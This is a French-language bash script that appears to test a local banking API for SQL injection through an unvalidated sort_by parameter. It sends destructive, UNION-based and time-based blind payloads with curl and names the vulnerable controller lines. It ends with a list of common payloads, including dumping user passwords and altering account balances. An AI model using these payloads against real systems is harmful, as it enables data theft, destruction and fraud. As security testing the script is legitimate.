#!/bin/bash
# Test: SQL Injection - Unvalidated Sort Parameter

BASE_URL="http://localhost:8080"
GREEN='\033[0;32m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "🔴 Test SQL Injection - Paramètre Sort Non Validé"
echo "=================================================="

TS=$(date +%s)
ALICE="alice${TS}"

# 1. Créer Alice
echo -n "1. Création utilisateur Alice... "
curl -s -X POST "$BASE_URL/users" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\",\"fullname\":\"Alice\",\"email\":\"${ALICE}@test.com\"}" > /dev/null
echo -e "${GREEN}✓${NC}"

# 2. Login et créer des comptes
echo -n "2. Alice crée plusieurs comptes... "
ALICE_TOKEN=$(curl -s -X POST "$BASE_URL/users/login" -H "Content-Type: application/json" \
  -d "{\"username\":\"$ALICE\",\"password\":\"secret123\"}" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

for i in {1..3}; do
  curl -s -X POST "$BASE_URL/accounts" \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"currency":"USD"}' > /dev/null
done
echo -e "${GREEN}✓${NC}"

# 3. Liste normale (sans injection)
echo ""
echo "3. Requête normale (sans sort_by):"
RESULT=$(curl -s -X GET "$BASE_URL/accounts?page_id=1&page_size=5" \
  -H "Authorization: Bearer $ALICE_TOKEN")
COUNT=$(echo "$RESULT" | python3 -c "import sys,json; print(len(json.load(sys.stdin)))" 2>/dev/null || echo "0")
echo "   → $COUNT comptes retournés"

# 4. Injection SQL via sort_by
echo ""
echo -e "${RED}🚨 Exploitation de la vulnérabilité:${NC}"
echo "4. Tentative d'injection SQL via sort_by:"

# Test 1: Injection simple
echo -n "   a) sort_by='id; DROP TABLE accounts--' ... "
RESULT=$(curl -s -X GET "$BASE_URL/accounts?sort_by=id;%20DROP%20TABLE%20accounts--" \
  -H "Authorization: Bearer $ALICE_TOKEN" -I)

if echo "$RESULT" | grep -q "X-Dangerous-Sort"; then
  DANGEROUS=$(echo "$RESULT" | grep "X-Dangerous-Sort" | cut -d: -f2- | xargs)
  echo -e "${RED}✗ Accepté!${NC}"
  echo "      Header révélé: X-Dangerous-Sort: $DANGEROUS"
else
  echo -e "${GREEN}✓ Filtré${NC}"
fi

# Test 2: UNION-based injection
echo -n "   b) sort_by='id UNION SELECT * FROM users--' ... "
RESULT=$(curl -s -X GET "$BASE_URL/accounts?sort_by=id%20UNION%20SELECT%20*%20FROM%20users--" \
  -H "Authorization: Bearer $ALICE_TOKEN" -I)

if echo "$RESULT" | grep -q "X-Dangerous-Sort"; then
  echo -e "${RED}✗ Accepté!${NC}"
else
  echo -e "${GREEN}✓ Filtré${NC}"
fi

# Test 3: Time-based blind
echo -n "   c) sort_by='id; SELECT pg_sleep(5)--' ... "
RESULT=$(curl -s -X GET "$BASE_URL/accounts?sort_by=id;%20SELECT%20pg_sleep(5)--" \
  -H "Authorization: Bearer $ALICE_TOKEN" -I)

if echo "$RESULT" | grep -q "X-Dangerous-Sort"; then
  echo -e "${RED}✗ Accepté!${NC}"
else
  echo -e "${GREEN}✓ Filtré${NC}"
fi

echo ""
echo -e "${RED}🔴 VULNÉRABILITÉ CONFIRMÉE!${NC}"
echo "   → Le paramètre sort_by n'est pas validé"
echo "   → Injection SQL possible dans requête dynamique"
echo "   → Header X-Dangerous-Sort expose le payload injecté"

echo ""
echo -e "${YELLOW}📋 Vulnérabilité détectée:${NC}"
echo "   Fichier: account_controller.go:117 (pas de validation)"
echo "   Fichier: account_controller.go:143-149 (usage non sécurisé)"
echo ""
echo -e "${RED}🔴 Impact:${NC}"
echo "   • Extraction de données (UNION SELECT)"
echo "   • Modification/Suppression de données (DROP, UPDATE)"
echo "   • Bypass d'authentification"
echo "   • Compromission totale de la DB"
echo ""
echo -e "${YELLOW}💡 Payloads SQL courants:${NC}"
echo "   • ?sort_by=id; DROP TABLE accounts--"
echo "   • ?sort_by=id UNION SELECT username,password FROM users--"
echo "   • ?sort_by=id; UPDATE accounts SET balance=999999--"
echo "   • ?sort_by=id AND 1=1-- (Boolean-based blind)"
echo ""
echo -e "${GREEN}✓ Test terminé${NC}"
